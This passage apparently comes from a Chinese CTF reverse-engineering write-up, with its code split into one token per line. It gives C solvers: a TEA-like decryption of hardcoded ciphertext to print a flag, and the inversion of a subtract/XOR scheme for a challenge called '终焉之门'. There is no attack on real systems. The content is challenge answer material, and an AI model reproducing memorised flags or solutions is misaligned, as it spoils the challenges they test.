 i 
<
 round
;
 i
++
)
 
{
 
/* basic cycle start */

 v1 
-=
 
(
(
v0 
<<
 
2
)
 
+
 k2
)
 
^
 
(
v0 
+
 sum 
+
 
0xabcdef01
)
 
^
 
(
(
v0 
>>
 
5
)
 
+
 k3
)
;

 sum 
-=
 delta
;

 v0 
-=
 
(
(
v1 
<<
 
3
)
 
+
 k0
)
 
^
 
(
v1 
+
 sum
)
 
^
 
(
(
v1 
>>
 
4
)
 
+
 k1
)
;

 
}

 v
[
6
]
 
=
 v0
;
 v
[
7
]
 
=
 v1
;

}

int
 
main
(
)
 
{

 
uint32_t
 v9
[
9
]
;
 
// [rsp+20h] [rbp-30h]

 v9
[
0
]
 
=
 
0x877A62A6
;

 v9
[
1
]
 
=
 
1784017395
;

 v9
[
2
]
 
=
 
0xAE194847
;

 v9
[
3
]
 
=
 
0xB1E643E7
;

 v9
[
4
]
 
=
 
0xA94FE881
;

 v9
[
5
]
 
=
 
0x9BC8A28A
;

 v9
[
6
]
 
=
 
0xC4CFAA9F
;

 v9
[
7
]
 
=
 
0xF1A00CA1
;

 v9
[
8
]
 
=
 
0
;

 
unsigned
 
int
 key
[
]
 
=
 
{
 
0xa56babcd
,
0xffffffff
,
0xffffffff
,
0xa56babcd
 
}
;

 
decrypt
(
(
uint32_t
*
)
v9
,
 key
,
 
64
)
;

 
char
*
 flag 
=
 
(
char
*
)
v9
;

 
printf
(
"%s"
,
 v9
)
;

}
```

### 终焉之门

里面代码解密之后能直接读，一开始以为写入的是short，看错了导致卡了好一阵，仔细调了一下才意识到是 char：

```c
unsigned
 
short
 encccc
[
]
 
=
 
{
 
243
,
130
,
6
,
509
,
336
,
56
,
178
,
222
,
346
,
407
,
156
,
471
,
110
,
40
,
326
,
151
 
}
;

for
 
(
int
 i 
=
 
0
;
 i 
<
 
16
;
 i
++
)
 
{

 encccc
[
i
]
 
-=
 
20
;

}

unsigned
 
short
 keyyy
[
]
 
=
 
{
 
176
,
200
,
250
,
134
,
110
,
143
,
175
,
191
,
201
,
100
,
215
,
195
,
227
,
239
,
135
 
}
;

unsigned
 
int
 op
[
]
 
=
 
{
 
1
,
0
,
0
,
1
,
1
,
0
,
1
,
1
,
1
,
1
,
1
,
1
,
0
,
0
,
1
,
0
 
}
;

for
 
(
int
 i 
=
 
1
;
 i 
<
16
;
 i
++
)
 
{

 
if
 
(
op
[
i
]
 
==
 
0
)
 
{

 encccc
[
i
]
 
=
 keyyy
[
i 
-
 
1
]
 
-
 encccc
[
i
]
;

 
}

 
else
 
{

 encccc
[
i
]
 
=
 encccc
[
i
]
-
 keyyy
[
i 
-
 
1
]
;

 
}

 encccc
[
i
]
 
^=
 encccc
[
i 
-
 
1
]
;

}

for
 
(
int
 i 
=
 
0
;
 i 
<
 
16
;
 i
++
)
 
{

 
printf
(
"%x"
,
 encccc
[
i
]
)
;

}
```
